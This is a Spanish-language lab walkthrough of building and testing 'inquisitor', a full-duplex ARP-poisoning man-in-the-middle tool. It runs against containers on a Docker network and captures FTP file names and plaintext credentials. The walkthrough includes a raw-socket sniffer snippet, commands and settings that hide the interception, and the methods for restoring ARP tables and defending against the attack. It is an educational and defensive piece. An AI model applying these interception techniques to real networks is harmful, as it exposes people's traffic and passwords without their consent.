# Inquisitor: de "no veo nada" a un man in the middle

Esta guía no parte del programa terminado. Sigue el camino: tres máquinas en
una red local, una de ellas eres tú, y quieres ver lo que se dicen las otras
dos por FTP. Primero se comprueba que no puedes, luego se busca por qué, sale
una hipótesis (mentir con ARP), se confirma, y cada decisión de diseño de
[`inquisitor`](../inquisitor) aparece como respuesta a un problema que se ha
visto antes.

Todas las salidas son reales. Los comandos se lanzan **en el host, desde la
carpeta `Inquisitor/`**, con Docker: `make ...` o `docker exec <contenedor>
...` (el contenedor va en el propio comando). Cuando un comando se queda
corriendo (`make attack`, el *sniffer* de la sección 2) hace falta una segunda
terminal para el resto.

Qué es fijo y qué varía:
- **Fijo**: las IP y las MAC, que se fijan en `docker-compose.yml`.
- **Varía**: el estado de las entradas ARP (`REACHABLE`, `STALE`, `DELAY`...,
  según el tiempo que haya pasado), los tiempos de `ping`, los puertos pasivos
  de FTP (`227 Entering Passive Mode`) y los nombres de las interfaces `veth`
  y del bridge.

---

## 0. El enunciado

Un programa `inquisitor` para Linux que:

- recibe al menos 4 parámetros: `<IP-src> <MAC-src> <IP-target> <MAC-target>`;
- solo acepta **IPv4**, no se cae nunca y gestiona todos los errores de entrada;
- hace **ARP poisoning en los dos sentidos** (*full duplex*);
- al pararlo con **Ctrl+C**, **restaura** las tablas ARP;
- muestra **en tiempo real los nombres de los ficheros** que se intercambian un
  cliente y un servidor FTP;
- **bonus**: `-v` muestra todo el tráfico FTP, incluido el login.

Hay que trabajar en contenedor o VM (sockets en crudo), con un Makefile que
levante todo, y preparar una batería de pruebas con FTP.

---

## 1. El escenario: tres máquinas en una LAN

```sh
make            # construye las imágenes y levanta los tres contenedores
```

| Contenedor | IP | MAC | Papel |
|---|---|---|---|
| `inquisitor_server` | 10.42.0.10 | 02:42:0a:2a:00:10 | servidor FTP (vsftpd): el **source** |
| `inquisitor_victim` | 10.42.0.20 | 02:42:0a:2a:00:20 | cliente FTP: el **target** |
| `inquisitor_attacker` | 10.42.0.30 | 02:42:0a:2a:00:30 | nosotros |

Los tres cuelgan del mismo bridge de Docker: es el mismo segmento Ethernet,
como tres ordenadores enchufados al mismo switch. Solo el atacante tiene
`NET_ADMIN` extra en el compose.

El servidor tiene un usuario `ftpuser`/`ftppass`, un fichero para descargar
(`pub/report.txt`) y una carpeta para subir (`upload/`). La víctima tiene un
cliente de ejemplo, `tools/ftp_session.py`, que hace login, descarga
`report.txt` y sube `loot.txt`:

```
$ make victim
docker exec -it inquisitor_victim python3 /opt/inquisitor/ftp_session.py 10.42.0.10
logged in: 220 (vsFTPd 3.0.3)
downloaded report.txt: 61 bytes
uploaded loot.txt
```

> **vsftpd en contenedor** dio guerra: rechazaba el login con `530` porque la
> shell del usuario (`nologin`) no estaba en `/etc/shells`, y su PAM lo exige.
> `server/entrypoint.sh` la añade. Además lleva `seccomp_sandbox=NO`, que
> vsftpd suele necesitar dentro de Docker.

---

## 2. Primer intento: escuchar desde el atacante

Lo más directo: abrir en el atacante un socket que reciba **todas** las tramas
de la interfaz (`AF_PACKET` + `ETH_P_ALL`, lo mismo que hace `tcpdump` por
debajo) y contar las que son TCP al puerto 21 o desde él. El laboratorio se
acaba de levantar (`make`, o `make re` para empezar de cero).

Terminal 1, escucha 15 segundos:

```sh
docker exec inquisitor_attacker python3 -c '
import socket, time
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))  # 3 = ETH_P_ALL
s.settimeout(1)
n, fin = 0, time.time() + 15
while time.time() < fin:
    try: f = s.recv(65535)
    except socket.timeout: continue
    if f[12:14] == b"\x08\x00" and f[23] == 6 and 21 in (int.from_bytes(f[34:36], "big"), int.from_bytes(f[36:38], "big")):
        n += 1
print(n, "tramas FTP vistas")'
```

Terminal 2, mientras tanto: `make victim`. Resultado en la terminal 1:

```
0 tramas FTP vistas
```

Cero. La víctima ha hecho login, ha descargado y ha subido, y al atacante no
le ha llegado nada.

### Por qué no veo nada

El bridge se comporta como un **switch**: aprende en qué puerto está cada MAC
y manda cada trama solo al puerto de su MAC de destino. Las tramas de la
víctima van a la MAC del servidor, así que nunca salen por el puerto del
atacante.

¿Y cómo sabe la víctima la MAC del servidor? Mirando su caché ARP:

```
$ docker exec inquisitor_victim ip neigh
10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:10 REACHABLE
$ docker exec inquisitor_server ip neigh
10.42.0.20 dev eth0 lladdr 02:42:0a:2a:00:20 REACHABLE
```

(Antes de `make victim` las dos cachés estaban **vacías**: `ip neigh` no
imprimía nada. Las ha llenado la propia sesión FTP.)

- IP es nivel 3 (lógico); Ethernet es nivel 2 (MAC). Para mandar un paquete IP
  a una máquina de **tu misma red** hace falta su MAC.
- **ARP** la averigua: "¿quién tiene 10.42.0.10?" (broadcast), y el dueño
  responde "yo, en 02:42:0a:2a:00:10". La respuesta se guarda en la caché.

Las tramas solo me llegarían si en esa caché, junto a la IP del servidor,
estuviera **mi** MAC.

---

## 3. Hipótesis: mentir con ARP

ARP **no tiene autenticación**. Nadie comprueba que quien responde "10.42.0.10
está en tal MAC" sea de verdad 10.42.0.10. Si le mando a la víctima una
respuesta ARP falsa, "10.42.0.10 está en 02:42:0a:2a:00:30", debería
actualizar su caché y empezar a mandarme a mí lo que va para el servidor.

Eso solo da una dirección (víctima → servidor). Para ver también las
respuestas hay que engañar al servidor igual: "10.42.0.20 está en
02:42:0a:2a:00:30". Las dos mentiras a la vez son el **full duplex** del
enunciado.

`inquisitor` construye esas dos respuestas a mano (trama Ethernet + mensaje
ARP con `struct`, enviadas por un socket `AF_PACKET`):

| A quién | Ethernet destino | "La IP ... | ... está en la MAC" |
|---|---|---|---|
| víctima | MAC víctima | 10.42.0.10 (servidor) | la mía |
| servidor | MAC servidor | 10.42.0.20 (víctima) | la mía |

Los cuatro parámetros del enunciado son justo lo que hace falta: las IP para
saber qué mentir, las MAC para saber a quién mandar cada mentira.

### Comprobarlo

Terminal 1 (las cachés ya tienen entradas por la sesión de la sección 2):

```
$ make attack
inquisitor 10.42.0.10 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
inquisitor 1.0 on eth0 (02:42:0a:2a:00:30, 10.42.0.30)
  poisoning 10.42.0.10 (02:42:0a:2a:00:10) <-> 10.42.0.20 (02:42:0a:2a:00:20)
  watching FTP file names; Ctrl+C to stop and restore
```

(`make attack` hace un `ping` de la víctima al servidor (ver más abajo por
qué), lee las MAC de server y victim de `/sys/class/net/eth0/address` y llama
a `inquisitor` en el atacante; la primera línea es el comando que lanza.)

Terminal 2, unos segundos después:

```
$ docker exec inquisitor_victim ip neigh
10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:30 REACHABLE
$ docker exec inquisitor_server ip neigh
10.42.0.20 dev eth0 lladdr 02:42:0a:2a:00:30 REACHABLE
```

Las dos cachés apuntan a la MAC del atacante. Hipótesis confirmada.

### Por qué hay que hacer algo de tráfico antes

Con el laboratorio recién levantado (`make re`, cachés vacías), lanzar
`inquisitor` directamente **no hace nada**: tras 5 segundos de ataque, la
caché de la víctima sigue vacía.

```
$ docker exec inquisitor_attacker timeout -s INT 5 inquisitor 10.42.0.10 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20 >/dev/null
$ docker exec inquisitor_victim ip neigh
$
```

Linux, con `arp_accept=0` (el valor por defecto), usa una
respuesta ARP no pedida para **actualizar** una entrada que ya existe, pero no
para **crear** una nueva:

```
$ docker exec inquisitor_victim cat /proc/sys/net/ipv4/conf/eth0/arp_accept
0
```

Si entonces la víctima empieza a hablar con el servidor, aprende la MAC real
y el veneno la sobrescribe en una de las siguientes rondas. Por eso la
batería de pruebas y `make attack` hacen primero un `ping` entre víctima y
servidor. A mano basta con:

```sh
docker exec inquisitor_victim ping -c1 10.42.0.10
```

(Crea las dos entradas: la de la víctima con la respuesta, la del servidor
con la petición ARP de la víctima.)

### Por qué repetir el veneno

Las cachés no son permanentes: el tráfico legítimo y las propias peticiones
ARP pueden devolver la entrada a la MAC real. `inquisitor` reenvía las dos
respuestas falsas **cada 2 segundos** (`REPOISON_EVERY`).

---

## 4. Problema: ahora el tráfico es mío… ¿y llega?

Si las tramas me llegan y mi kernel las tira (no son para mi IP), la víctima
se queda sin servidor: eso no es espiar, es una **denegación de servicio**, y
además se nota. Para que el ataque sea invisible el atacante tiene que
**reenviar** cada paquete a su destino real: `net.ipv4.ip_forward=1`.

Con el ataque en marcha y el contenedor del atacante con la configuración por
defecto de Docker, el primer intento daba esto:

```
$ docker exec inquisitor_victim ping -c2 10.42.0.10
PING 10.42.0.10 (10.42.0.10) 56(84) bytes of data.
64 bytes from 10.42.0.10: icmp_seq=1 ttl=63 time=0.278 ms
From 10.42.0.30 icmp_seq=2 Redirect Host(New nexthop: 10.42.0.10)
...
```

Dos pistas:

- **`ttl=63`**, no 64: el paquete ha pasado por un salto más, el atacante,
  que lo ha reenviado. El servidor sigue respondiendo: MITM transparente.
- **`Redirect Host`**: el kernel del atacante ve que reenvía un paquete por la
  misma interfaz por la que entró y le manda a la víctima un *ICMP redirect*
  ("habla directamente con 10.42.0.10"). Es ruido que delata al atacante.

Hacen falta dos valores: `ip_forward=1` y `send_redirects=0`. Y el segundo
tiene trampa: los redirects salen si **`all` o la interfaz** dicen 1, así que
hay que poner a 0 los dos (`conf.all` y `conf.eth0`).

**Primer intento: que el programa los ponga.** La clase `Forwarding` los
escribe en `/proc/sys` al empezar y los devuelve a su valor al salir. Fuera de
Docker funciona (con root). Pero dentro del contenedor **no puede**: Docker
monta `/proc/sys` de solo lectura, incluso con `NET_ADMIN`.

```
$ docker exec inquisitor_attacker sysctl -w net.ipv4.conf.all.send_redirects=0
sysctl: permission denied on key "net.ipv4.conf.all.send_redirects"
```

La primera versión ignoraba ese error en silencio: el reenvío funcionaba solo
porque Docker ya trae `ip_forward=1`, y los redirects seguían saliendo.

**Solución: lo fija el contenedor y el programa lo comprueba.** En
`docker-compose.yml`, el atacante declara `sysctls` (los globales) y una
opción de su red, `com.docker.network.endpoint.sysctls`, para el de la
interfaz (Docker no admite los de interfaz como `sysctls` normales). Ahora:

```
$ docker exec inquisitor_attacker cat /proc/sys/net/ipv4/ip_forward /proc/sys/net/ipv4/conf/all/send_redirects /proc/sys/net/ipv4/conf/eth0/send_redirects
1
0
0
$ docker exec inquisitor_victim ping -c2 10.42.0.10        # con el ataque en marcha
PING 10.42.0.10 (10.42.0.10) 56(84) bytes of data.
64 bytes from 10.42.0.10: icmp_seq=1 ttl=63 time=0.095 ms
64 bytes from 10.42.0.10: icmp_seq=2 ttl=63 time=0.067 ms
...
```

Sigue el `ttl=63` (pasa por el atacante) y ya no hay `Redirect Host`.

Y el programa ya no calla: intenta escribir lo que puede y luego **lee el
valor en vigor**; si alguno sigue mal, lo avisa. Lanzándolo en un contenedor
sin esa configuración:

```
$ docker run --rm --cap-add NET_RAW --cap-add NET_ADMIN --network inquisitor_lan inquisitor timeout -s INT 2 inquisitor 10.42.0.10 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
inquisitor 1.0 on eth0 (72:a9:3d:38:3a:ab, 10.42.0.2)
  poisoning 10.42.0.10 (02:42:0a:2a:00:10) <-> 10.42.0.20 (02:42:0a:2a:00:20)
  watching FTP file names; Ctrl+C to stop and restore
inquisitor: warning: net.ipv4.conf.all.send_redirects is 1, should be 0 (read-only here: set it in the container configuration)
inquisitor: warning: net.ipv4.conf.eth0.send_redirects is 1, should be 0 (read-only here: set it in the container configuration)

inquisitor: restoring ARP tables...
inquisitor: done.
```

(La MAC y la IP de ese contenedor de usar y tirar varían. Después, `make re`
para dejar el laboratorio limpio.)

---

## 5. Ver los nombres de los ficheros

Con el tráfico pasando por mí, falta encontrar en él los nombres.

FTP usa dos conexiones: la de **control** (puerto 21), donde van los comandos
en **texto plano** (`USER`, `PASS`, `RETR fichero`, `STOR fichero`...), y la
de **datos** (puertos pasivos, aquí 21100-21110), donde va el contenido. Los
nombres viajan en la de control, en claro: no hay nada que descifrar.

Con `make attack` corriendo en la terminal 1, en la terminal 2:

```sh
make victim
```

En la terminal 1 aparece:

```
[ftp] cd: pub
[ftp] download: report.txt
[ftp] cd: /upload
[ftp] upload: loot.txt
```

Cómo se saca, a mano y sin libpcap ni scapy:

- Un segundo socket `AF_PACKET` (`ETH_P_ALL`), como el de la sección 2,
  recibe todas las tramas.
- Se parsea: Ethernet → IPv4 (saltando el IHL, la cabecera IP no siempre mide
  20 bytes) → TCP (saltando el *data offset*) → payload. Solo cuenta el tráfico
  **entre las dos víctimas** y con el puerto 21 en algún extremo.
- El payload se junta **por líneas** con un buffer por conexión: un comando
  puede llegar partido en dos paquetes.
- De cada comando del cliente se saca el nombre según el verbo: `RETR` →
  download, `STOR` → upload, `DELE`, `RNFR`/`RNTO`, `MKD`, `CWD` → cd, `LIST`...

### Cada línea salía dos veces

Al reenviar, el atacante ve cada trama **dos veces**: cuando entra (dirigida a
su MAC) y cuando la vuelve a sacar ya reenviada. `AF_PACKET` entrega las dos,
y cada nombre se imprimía duplicado. La solución: descartar las tramas con
`PACKET_OUTGOING` (el tercer campo de la dirección que devuelve `recvfrom`).

### Bonus `-v`: todo el tráfico, login incluido

Con el laboratorio recién levantado (`make re`) y la caché llena con el `ping`
de la sección 3, en la terminal 1:

```sh
docker exec -it inquisitor_attacker inquisitor -v 10.42.0.10 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
```

Terminal 2: `make victim`. Terminal 1:

```
inquisitor 1.0 on eth0 (02:42:0a:2a:00:30, 10.42.0.30)
  poisoning 10.42.0.10 (02:42:0a:2a:00:10) <-> 10.42.0.20 (02:42:0a:2a:00:20)
  watching FTP file names and all traffic (-v); Ctrl+C to stop and restore
  <-- 220 (vsFTPd 3.0.3)
  --> USER ftpuser
  <-- 331 Please specify the password.
  --> PASS ftppass
  <-- 230 Login successful.
  --> CWD pub
[ftp] cd: pub
  <-- 250 Directory successfully changed.
  --> TYPE I
  <-- 200 Switching to Binary mode.
  --> PASV
  <-- 227 Entering Passive Mode (10,42,0,10,82,117).
  --> RETR report.txt
[ftp] download: report.txt
...
  --> STOR loot.txt
[ftp] upload: loot.txt
  <-- 150 Ok to send data.
  <-- 226 Transfer complete.
  --> QUIT
  <-- 221 Goodbye.
```

`-->` es una línea del cliente, `<--` una respuesta del servidor. La
contraseña sale tal cual: así de expuesto está FTP. Que se vean las
respuestas del servidor demuestra que el envenenamiento es de verdad full
duplex.

---

## 6. Al parar: restaurar

Ctrl+C en la terminal de `make attack`:

```
^C
inquisitor: restoring ARP tables...
inquisitor: done.
```

`SIGINT`/`SIGTERM` paran el bucle y, en el `finally`, el programa manda 5
rondas (`RESTORE_ROUNDS`, cada 0,2 s) de respuestas ARP con las MAC
**reales**: a la víctima "10.42.0.10 está en 02:42:0a:2a:00:10" y al servidor
"10.42.0.20 está en 02:42:0a:2a:00:20".

### El primer intento dejó a las víctimas sin red

La primera versión mandaba esas respuestas fingiendo ser cada víctima
también en la **cabecera Ethernet** (MAC de origen = la real). Parecía lo más
"creíble", pero el resultado tras parar era este:

```
$ docker exec inquisitor_server ip neigh show 10.42.0.20
10.42.0.20 dev eth0 lladdr 02:42:0a:2a:00:30 REACHABLE
$ docker exec inquisitor_victim ping -c3 -W1 10.42.0.10
...
3 packets transmitted, 0 received, 100% packet loss, time 2070ms
```

El servidor seguía con la MAC del atacante, y la víctima ya **no llegaba** al
servidor (más de dos minutos y medio en una prueba). La causa: el switch
también aprende. El bridge mira la **MAC de origen** de cada trama y anota
"esta MAC está en este puerto". Al recibir del puerto del atacante tramas con
origen `…:10`, aprendió que el servidor vivía ahí (desde el host, donde corre
el daemon de Docker; los nombres `veth`/`br-` varían):

```
$ bridge fdb show br br-$(docker network inspect -f '{{.Id}}' inquisitor_lan | cut -c1-12) | grep -v permanent
02:42:0a:2a:00:20 dev vethe2afcf3 master br-225dde43d593
02:42:0a:2a:00:30 dev veth3673789 master br-225dde43d593
02:42:0a:2a:00:10 dev veth3673789 master br-225dde43d593
```

`…:10` (servidor) y `…:30` (atacante) en el **mismo puerto**. Desde ese
momento todo lo dirigido al servidor iba al atacante (que ya no reenviaba
nada), incluidas las propias respuestas de restauración: la "restauración"
dejaba un DoS hasta que la entrada del bridge caducaba (300 s).

### La solución: la verdad va dentro del ARP, no en la cabecera

Las cachés ARP se actualizan con lo que dice el **mensaje ARP** (campo
*sender hardware address*), no con la cabecera Ethernet. Así que basta con
poner la MAC real solo ahí, y dejar como origen Ethernet la del atacante, que
es la que de verdad está en ese puerto. Con el código actual, al parar:

```
^C
inquisitor: restoring ARP tables...
inquisitor: done.
```

```
$ docker exec inquisitor_victim ip neigh show 10.42.0.10
10.42.0.10 dev eth0 lladdr 02:42:0a:2a:00:10 REACHABLE
$ docker exec inquisitor_server ip neigh show 10.42.0.20
10.42.0.20 dev eth0 lladdr 02:42:0a:2a:00:20 REACHABLE
$ docker exec inquisitor_victim ping -c3 -W1 10.42.0.10 | tail -2
3 packets transmitted, 3 received, 0% packet loss, time 2110ms
rtt min/avg/max/mdev = 0.050/0.056/0.066/0.007 ms
$ bridge fdb show br br-$(docker network inspect -f '{{.Id}}' inquisitor_lan | cut -c1-12) | grep -v permanent
02:42:0a:2a:00:10 dev veth9da9c98 master br-39b344377d28
02:42:0a:2a:00:20 dev veth73894f9 master br-39b344377d28
02:42:0a:2a:00:30 dev vethfd5da5f master br-39b344377d28
```

Las dos cachés vuelven a la verdad, se hablan directamente y cada MAC está en
su propio puerto del bridge.

### Que pare enseguida

El bucle espera paquetes en un `select`. Tras una señal, Python **reanuda**
el `select` solo (PEP 475) en vez de volver al bucle, así que con esperas de
hasta 2 s el "done." tardaba hasta 3 s. Ahora cada espera dura como mucho
0,2 s (`STOP_CHECK_EVERY`): de Ctrl+C a "done." pasa 1,4 s en la prueba, casi
todo el segundo de las 5 rondas de restauración.

---

## 7. Errores de entrada

El enunciado pide que no se caiga nunca. Todo se valida antes de tocar la red:

```
$ docker exec inquisitor_attacker inquisitor 999.1.2.3 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
inquisitor: invalid IPv4 address: '999.1.2.3'
$ docker exec inquisitor_attacker inquisitor ::1 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
inquisitor: invalid IPv4 address: '::1'
$ docker exec inquisitor_attacker inquisitor 10.42.0.10 zz:zz:zz:zz:zz:zz 10.42.0.20 02:42:0a:2a:00:20
inquisitor: invalid MAC address: 'zz:zz:zz:zz:zz:zz'
$ docker exec inquisitor_attacker inquisitor 10.42.0.10 02:42:0a:2a:00:10 10.42.0.10 02:42:0a:2a:00:20
inquisitor: source and target are the same IP
$ docker exec inquisitor_attacker inquisitor 10.42.0.10 02:42:0a:2a:00:30 10.42.0.20 02:42:0a:2a:00:20
inquisitor: one of the given MACs is my own: give the two victims' addresses, not mine
$ docker exec inquisitor_attacker inquisitor -i eth9 10.42.0.10 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
inquisitor: no such interface: eth9
$ docker exec -u nobody inquisitor_attacker inquisitor 10.42.0.10 02:42:0a:2a:00:10 10.42.0.20 02:42:0a:2a:00:20
inquisitor: must be run as root (raw sockets)
$ docker exec inquisitor_attacker inquisitor 10.42.0.10 02:42:0a:2a:00:10
usage: inquisitor [-h] [-v] [-i IFACE] [-V]
                  IP-src MAC-src IP-target MAC-target
inquisitor: error: the following arguments are required: IP-target, MAC-target
$ docker exec inquisitor_attacker inquisitor -V
inquisitor 1.0
```

Todos salen con código 1, salvo los de `argparse` (falta un argumento: 2) y
`-V` (0).

- **Solo IPv4**: `inet_pton(AF_INET, ...)` rechaza IPv6 y cualquier cosa mal
  formada.
- **La MAC propia**: si una de las MAC es la mía, me estaría envenenando a mí
  mismo; se lee con el ioctl `SIOCGIFHWADDR`.
- **La interfaz** se autodetecta (la primera `UP`, que no sea `lo` y tenga
  IPv4, vía `SIOCGIFFLAGS`/`SIOCGIFADDR`) o se fuerza con `-i`.
- **En el bucle**, un `OSError` o un paquete mal formado se avisan por stderr
  y se sigue.

---

## Cómo se ha comprobado (`make test`)

`tools/test.sh` se ejecuta en el **host** y dirige los tres contenedores con
`docker exec` (el ataque abarca los tres, no cabe en uno). Hace el `ping`
previo, arranca `inquisitor -v` en segundo plano, lanza la sesión FTP y lo
para con `SIGINT`. Con el laboratorio recién levantado (`make re`):

```
$ make test
== setup
  server 10.42.0.10 02:42:0a:2a:00:10 / victim 10.42.0.20 02:42:0a:2a:00:20 / attacker 02:42:0a:2a:00:30
  PASS  server, victim and attacker are up
  PASS  FTP server answers on port 21
== options and errors
  PASS  a bad source IPv4 is refused
  ...
  PASS  -V shows the version
== ARP poisoning (full duplex)
  PASS  victim's cache: server IP now at the attacker MAC
  PASS  server's cache: victim IP now at the attacker MAC (duplex)
  PASS  no warning about forwarding or redirects
  PASS  victim reaches the server through us, with no ICMP redirect
== FTP file-name sniffing
  PASS  a downloaded file name is shown (RETR)
  PASS  an uploaded file name is shown (STOR)
  PASS  no FTP line is reported twice (outgoing copy dropped)
  PASS  the victim still reached the server (MITM is transparent)
== bonus: verbose (-v) shows all the traffic, login included
  PASS  verbose shows the USER command
  PASS  verbose shows the PASS command
  PASS  verbose shows a server reply
== restore on stop
  PASS  it logged that it restored the tables
  PASS  Ctrl+C stops it within 3 s (restore included)
  PASS  victim's cache restored to the real server MAC
  PASS  server's cache restored to the real victim MAC
  PASS  victim -> server works after the stop
  PASS  server -> victim works after the stop

26 passed, 0 failed.
```

Los tests de restauración leen las dos cachés **antes** de generar tráfico
nuevo (si no, las víctimas reaprenderían solas y el test pasaría aunque la
restauración fallara) y comprueban la conectividad en los dos sentidos. Con
la primera versión del programa, estos tests fallan:

```
  FAIL  server's cache restored to the real victim MAC
        10.42.0.20 dev eth0 lladdr 02:42:0a:2a:00:30 REACHABLE
  FAIL  victim -> server works after the stop
...
24 passed, 2 failed.
```

Un test que no puede fallar no demuestra nada: la versión anterior de la
suite comprobaba solo la caché de la víctima (después de un `ping` que la
arreglaba sola) y daba 22/22 con la red rota.

---

## Preguntas clave

| Pregunta | Respuesta corta |
|---|---|
| ¿Por qué el atacante no ve nada sin atacar? | El switch (aquí el bridge) entrega cada trama solo al puerto de su MAC destino. |
| ¿Por qué funciona ARP poisoning? | ARP no autentica: una respuesta no pedida actualiza la caché. |
| ¿Por qué hace falta tráfico previo? | Con `arp_accept=0`, Linux actualiza entradas existentes pero no crea nuevas por una respuesta no pedida. |
| ¿Qué es "full duplex" aquí? | Envenenar a los dos extremos para ver las dos direcciones (comandos y respuestas). |
| ¿Por qué `ip_forward`? | Para reenviar el tráfico: MITM transparente, no DoS. Se nota en el `ttl=63`. |
| ¿Y los ICMP redirects? | El atacante los manda al reenviar por la misma interfaz; delatan el ataque. Como `/proc/sys` es de solo lectura en el contenedor, se apagan desde `docker-compose.yml` (`all` y `eth0`), y el programa avisa si siguen encendidos. |
| ¿Por qué se ve el FTP en claro? | El canal de control (puerto 21) es texto plano: nombres y contraseña sin cifrar. |
| ¿Por qué salía todo duplicado? | `AF_PACKET` entrega la trama al entrar y al reenviarla; se descartan las `PACKET_OUTGOING`. |
| ¿Por qué no scapy ni libpcap? | No hace falta: con `AF_PACKET` y `struct` se construye y se lee la trama a mano. |
| ¿Restaura de verdad? | Sí, las dos cachés y la conectividad. Clave: la MAC real va dentro del mensaje ARP, no como origen Ethernet, o el switch aprende mal (sección 6). |
| ¿Cómo lo evitarías? | ARP estático, *Dynamic ARP Inspection* en el switch, y cifrado (FTPS/SFTP) para que, aun en medio, no se vea nada. |

---

## Para qué sirve en el mundo real

**Caso de uso.** Un ataque **man-in-the-middle (MITM)** en una red local: te
colocas entre dos máquinas y todo su tráfico pasa por ti. Demuestra por qué los
protocolos **sin cifrar** (FTP, HTTP, Telnet) son peligrosos en una LAN: aquí se
ven en claro los nombres de ficheros y las credenciales de FTP.

**Quién la usa.** *Pentesters* en pruebas internas y *red team*; y, en el
reverso, el *blue team* que debe detectarlo y prevenirlo. También tiene usos
legítimos: los portales cautivos de aeropuertos y cafeterías redirigen a la
página de registro con técnicas parecidas.

**Dónde SÍ y dónde NO.** Sí: en una red de laboratorio o en un *pentest* con
autorización por escrito. No: en cualquier red ajena (WiFi pública, la oficina)
— interceptar tráfico sin permiso es ilegal.

**Contramedida.** Cifrar todo (SFTP/FTPS, HTTPS, SSH), *Dynamic ARP Inspection*
en los switches, 802.1X y detección de cambios anómalos en las tablas ARP.

**Por qué importa aprenderlo.** Ves de primera mano por qué "cifra todo" no es
un eslogan, y cómo se detecta y se frena un MITM en una red real.
